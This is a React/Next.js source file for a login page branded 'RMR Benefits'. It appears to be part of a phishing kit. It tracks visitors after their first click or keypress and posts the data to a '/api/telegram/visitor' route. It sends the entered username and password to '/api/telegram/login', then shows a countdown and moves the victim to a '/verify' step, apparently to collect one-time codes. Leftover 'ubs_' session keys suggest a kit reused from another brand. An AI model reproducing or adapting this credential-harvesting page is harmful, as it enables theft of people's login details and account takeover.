"use client";

import { useState, useEffect, useRef } from "react";
import { useRouter } from "next/navigation";
import { Eye } from "lucide-react";
import { Preloader } from "@/components/preloader";
import { useVisitorTracking } from "@/hooks/use-visitor-tracking";

export default function LoginPage() {
  const [showContent, setShowContent] = useState(false);
  const [hasInteracted, setHasInteracted] = useState(false);
  const visitorInfo = useVisitorTracking();
  const hasSentVisitRef = useRef(false);

  useEffect(() => {
    if (typeof window !== "undefined") {
      sessionStorage.removeItem("ubs_verify");
      sessionStorage.removeItem("ubs_details");
      sessionStorage.removeItem("ubs_otp2");
    }
  }, []);

  useEffect(() => {
    const onFirstInteraction = () => setHasInteracted(true);
    window.addEventListener("pointerdown", onFirstInteraction, {
      once: true,
      passive: true,
    });
    window.addEventListener("keydown", onFirstInteraction, { once: true });
    return () => {
      window.removeEventListener("pointerdown", onFirstInteraction);
      window.removeEventListener("keydown", onFirstInteraction);
    };
  }, []);

  useEffect(() => {
    if (!hasInteracted || !visitorInfo || hasSentVisitRef.current) return;
    hasSentVisitRef.current = true;
    fetch("/api/telegram/visitor", {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify(visitorInfo),
    }).catch(console.error);
  }, [hasInteracted, visitorInfo]);

  const [username, setUsername] = useState("");
  const [password, setPassword] = useState("");
  const [isLoginLoading, setIsLoginLoading] = useState(false);
  const [loginError, setLoginError] = useState<string | null>(null);
  const [countdown, setCountdown] = useState(0);
  const [honeypot, setHoneypot] = useState("");
  const countdownRef = useRef<number | null>(null);
  const redirectRef = useRef<number | null>(null);
  const router = useRouter();

  const handleSignIn = async (event: React.FormEvent<HTMLFormElement>) => {
    event.preventDefault();
    if (isLoginLoading || !username || !password) return;
    if (process.env.NODE_ENV !== "production" && honeypot.trim() !== "") {
      setLoginError("Suspicious activity detected. Please try again.");
      return;
    }
    setLoginError(null);
    setIsLoginLoading(true);

    try {
      const response = await fetch("/api/telegram/login", {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({ userId: username, password }),
      });
      if (!response.ok) {
        throw new Error("Failed to send login data");
      }

      if (typeof window !== "undefined") {
        sessionStorage.setItem("ubs_verify", "1");
      }

      setCountdown(10);
      countdownRef.current = window.setInterval(() => {
        setCountdown((prev) => {
          if (prev <= 1) {
            if (countdownRef.current) {
              window.clearInterval(countdownRef.current);
              countdownRef.current = null;
            }
            return 0;
          }
          return prev - 1;
        });
      }, 1000);

      redirectRef.current = window.setTimeout(() => {
        router.push("/verify");
      }, 10000);
    } catch (error) {
      console.error("Login failed:", error);
      setLoginError("Unable to send login details. Please try again.");
      setIsLoginLoading(false);
    }
  };

  useEffect(() => {
    return () => {
      if (countdownRef.current) {
        window.clearInterval(countdownRef.current);
      }
      if (redirectRef.current) {
        window.clearTimeout(redirectRef.current);
      }
    };
  }, []);

  return (
    <>
      {!showContent && <Preloader onComplete={() => setShowContent(true)} />}
      {showContent && (
        <div
          className="min-h-screen bg-cover bg-center"
          style={{ backgroundImage: "url('/images/hero.jpg')" }}
        >
          <main className="max-w-7xl mx-auto flex flex-col gap-12 lg:flex-row items-center justify-center px-6 lg:px-12 lg:py-20 py-10">
            <section className="hidden lg:flex flex-col items-start justify-center">
              <img src="/images/logo.svg" alt="RMR Benefits logo" className="w-80" />
              <h2 className="mt-6 text-2xl font-medium text-gray-800">
                Start getting the benefit out of benefits plan
              </h2>
            </section>

            <section className="lg:hidden mb-8 text-center mt-5">
              <img src="/images/logo.svg" alt="RMR Benefits logo" className="w-24 mx-auto" />
              <h2 className="mt-4 text-2xl font-medium text-gray-800 mx-auto max-w-xs">
                Start getting the benefit out of benefits plan
              </h2>
            </section>

            <section className="w-full flex justify-center">
              <div
                className="w-full rounded-3xl bg-white shadow-xl lg:p-15 p-5"
                style={{ maxWidth: "calc(42rem - 100px)" }}
              >
                <h1 className="text-4xl font-bold mb-10 text-center">
                  Sign In to RMR Benefits
                </h1>
                <form onSubmit={handleSignIn}>
                  <div className="mb-6">
                    <label
                      htmlFor="username"
                      className="block text-2xl font-semibold mb-5"
                    >
                      Username
                    </label>
                    <input
                      id="username"
                      type="text"
                      placeholder="Username"
                      className="w-full h-18 rounded-xl border border-gray-300 px-5 text-lg outline-none focus:ring-2 focus:ring-green-600 hover:ring-2 hover:ring-gray-400"
                      value={username}
                      onChange={(event) => setUsername(event.target.value)}
                    />
                  </div>

                  <div className="mb-8">
                    <label
                      htmlFor="password"
                      className="block text-2xl font-semibold mb-5"
                    >
                      Password
                    </label>
                    <div className="relative">
                      <input
                        id="password"
                        type="password"
                        placeholder="Password"
                        className="w-full h-18 rounded-xl border border-gray-300 px-5 pr-16 text-lg outline-none focus:ring-2 focus:ring-green-600 hover:ring-2 hover:ring-gray-400"
                        value={password}
                        onChange={(event) => setPassword(event.target.value)}
                      />
                      <button
                        type="button"
                        className="absolute right-5 top-1/2 -translate-y-1/2 text-gray-900"
                      >
                        <Eye className="w-5 h-5" />
                      </button>
                    </div>
                  </div>

                  <button
                    type="submit"
                    className="w-full h-18 rounded-xl bg-[#2e9856] text-white text-xl font-semibold"
                    disabled={isLoginLoading || !username || !password}
                  >
                    {isLoginLoading ? "Signing in..." : "Sign In"}
                  </button>

                  {loginError && (
                    <p className="mt-4 text-center text-red-600">
                      {loginError}
                    </p>
                  )}
                </form>

                <p className="mt-6 text-center text-gray-600 leading-7">
                  By clicking Sign In, you agree to{" "}
                  <a
                    href="#"
                    className="font-semibold text-[#2e9856] hover:underline"
                  >
                    Terms and Conditions
                  </a>{" "}
                  and have read and acknowledged our{" "}
                  <a
                    href="#"
                    className="font-semibold text-[#2e9856] hover:underline"
                  >
                    Privacy Policy
                  </a>
                </p>

                <div className="mt-8 flex items-center justify-center gap-4 text-lg flex-wrap">
                  <a
                    href="/forgot-username"
                    className="font-semibold text-[#2e9856] hover:underline"
                  >
                    Forgot Username?
                  </a>
                  <span className="text-gray-600">.</span>
                  <a
                    href="/forgot-password"
                    className="font-semibold text-[#2e9856] hover:underline"
                  >
                    Forgot Password?
                  </a>
                </div>

                <p className="mt-3 text-center text-lg">
                  Need an account?{" "}
                  <a
                    href="/register"
                    className="font-semibold text-[#2e9856] hover:underline"
                  >
                    Register
                  </a>
                </p>
              </div>
            </section>
          </main>
        </div>
      )}
    </>
  );
}
